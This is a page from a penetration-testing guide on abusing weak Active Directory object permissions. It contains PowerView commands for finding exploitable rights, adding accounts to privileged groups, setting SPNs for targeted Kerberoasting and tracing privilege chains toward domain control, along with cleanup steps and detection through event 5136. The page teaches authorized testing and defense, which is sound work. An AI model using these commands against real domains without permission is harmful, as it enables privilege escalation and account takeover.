[Home](../README.md) / [Active Directory](README.md) / Active Directory: Permissions

# ACL abuse: weak object permissions

| Reference | Details |
|---|---|
| **Summary** | A user holds rights over other accounts, groups or computers. |
| **Impact** | Password resets, new group members and paths to domain administrator. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-732](https://cwe.mitre.org/data/definitions/732.html), [CWE-269](https://cwe.mitre.org/data/definitions/269.html) |
| **Tools** | BloodHound, PowerView |
| **Remediation** | Review delegated rights and remove those that are not needed. |
| **Practice** | 5 step-by-step tests |

**On this page:** [Important rights](#important-rights) · [How rights are stored](#how-rights-are-stored) · [Rights and how they are proved](#rights-and-how-they-are-proved) · [Tests](#tests) · [Reading the results](#reading-the-results) · [Reading event 5136](#reading-event-5136) · [Mitigation](#mitigation)

## Important rights

| Right | What it allows |
|---|---|
| `GenericAll` | Full control |
| `GenericWrite` | Change attributes, such as an SPN |
| `WriteDacl` | Give yourself more rights |
| `WriteOwner` | Become the owner |
| `ForceChangePassword` | Reset a password without knowing it |
| `AddMember`, `AddSelf` | Change group members |
| `AllExtendedRights` | Password reset and more |

## How rights are stored

Each object in the directory has a security descriptor with two lists:

| List | Purpose |
|---|---|
| DACL | Who may access the object |
| SACL | Which access is written to the log |

Each entry (ACE) has four parts: the SID it applies to, the type (allow, deny or audit), inheritance flags and the rights. An object **without** a DACL gives everyone full access. An **empty** DACL gives nobody access.

Wrong rights are common, because delegation is done quickly and never reviewed. A vulnerability scanner does not find them.

## Rights and how they are proved

| Right on the object | PowerView function | Object |
|---|---|---|
| `ForceChangePassword` | `Set-DomainUserPassword` | User |
| `AddMember`, `AddSelf` | `Add-DomainGroupMember` | Group |
| `GenericWrite` | `Set-DomainObject` | User, group or computer |
| `WriteOwner` | `Set-DomainObjectOwner` | Any |
| `WriteDacl` | `Add-DomainObjectACL` | Any |
| `GenericAll` | All of them | Any |

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Find weak rights</b></summary>

**Goal:** List what an account you control can change.

**Method:** Start from your own account, then repeat for each new account.

**Steps**

1. Get the SID of the account and search for its rights:

```powershell
Import-Module .\PowerView.ps1
$sid = Convert-NameToSid USER
Get-DomainObjectACL -ResolveGUIDs -Identity * | Where-Object { $_.SecurityIdentifier -eq $sid }
```

2. Check the rights of its groups as well.
3. In BloodHound, open the user and read **Outbound Object Control**.
4. Write down the path before you change anything.

</details>

<details>
<summary><b>Test 2: Prove a right over a group</b></summary>

**Goal:** Show that a user can join a privileged group.

**Method:** Add a test account, check it and remove it.

**Steps**

1. Get approval and note the current members.
2. Add the account:

```powershell
Add-DomainGroupMember -Identity "GROUP" -Members "TEST_USER" -Verbose
Get-DomainGroupMember -Identity "GROUP" | Select MemberName
```

3. Remove it and check again:

```powershell
Remove-DomainGroupMember -Identity "GROUP" -Members "TEST_USER" -Verbose
```

</details>

<details>
<summary><b>Test 3: Prove a right over a user</b></summary>

**Goal:** Show control over an account without changing its password.

**Method:** With `GenericWrite`, add a temporary SPN and request a ticket. This is targeted Kerberoasting.

**Steps**

1. Add the SPN:

```powershell
Set-DomainObject -Identity TARGET_USER -Set @{serviceprincipalname='test/ACLTEST'} -Verbose
```

2. Request a ticket as shown in [Kerberoasting](13-kerberoasting.md).
3. Remove the SPN. Do not use this if the account already has one, because it is cleared:

```powershell
Set-DomainObject -Identity TARGET_USER -Clear serviceprincipalname -Verbose
```

4. Avoid password resets on real accounts. The old password cannot be restored by the tester.

</details>

<details>
<summary><b>Test 4: Follow a chain of rights</b></summary>

**Goal:** Show how several small rights lead to a privileged account.

**Method:** Check the rights of each account or group that the previous step controls.

**Steps**

1. Start with your account and find its rights:

```powershell
$sid = Convert-NameToSid USER_A
Get-DomainObjectACL -ResolveGUIDs -Identity * | Where-Object { $_.SecurityIdentifier -eq $sid } | Select ObjectDN,ActiveDirectoryRights,ObjectAceType
```

2. Repeat the query for the object that you found.
3. Check nested groups. A right of the outer group also applies to members of the inner group:

```powershell
Get-DomainGroup -Identity "GROUP_B" | Select memberof
```

4. Write the full chain, for example:

| Step | Account or group | Right | Target |
|---|---|---|---|
| 1 | User A | `ForceChangePassword` | User B |
| 2 | User B | `GenericWrite` | Group C |
| 3 | Group C, inside group D | `GenericAll` | User E |
| 4 | User E | Replication rights | Domain |

5. Report the chain. Do steps that change objects only with approval.

</details>

<details>
<summary><b>Test 5: Clean up in the correct order</b></summary>

**Goal:** Restore every change after an approved test.

**Method:** Undo the last change first, because an earlier removal could take away your own right.

**Steps**

1. Remove the temporary SPN.
2. Remove the account from the group.
3. Ask the client to set a new password for the changed user.
4. Check each object and list all changes in the report.

</details>

## Reading the results

- `ObjectAceType : User-Force-Change-Password` is the right to reset a password. Without `-ResolveGUIDs` you only see `00299570-246d-11d0-a768-00aa006e0529`.
- `ObjectAceType : Self-Membership` allows an account to add itself to a group.
- `Find-InterestingDomainAcl` prints thousands of lines. A query for one known SID is easier to read.

## Reading event 5136

The event shows the new rights in a short code called SDDL. Convert it with:

```powershell
ConvertFrom-SddlString "SDDL_TEXT" | Select -ExpandProperty DiscretionaryAcl
```

## Mitigation

- Review rights with BloodHound at regular times.
- Delegate to groups with a clear owner, not to single users.
- Alert on event 5136 for changes to objects, and on group changes.

---

Previous: [Kerberos delegation](16-kerberos-delegation.md) | Next: [DCSync](18-dcsync.md)
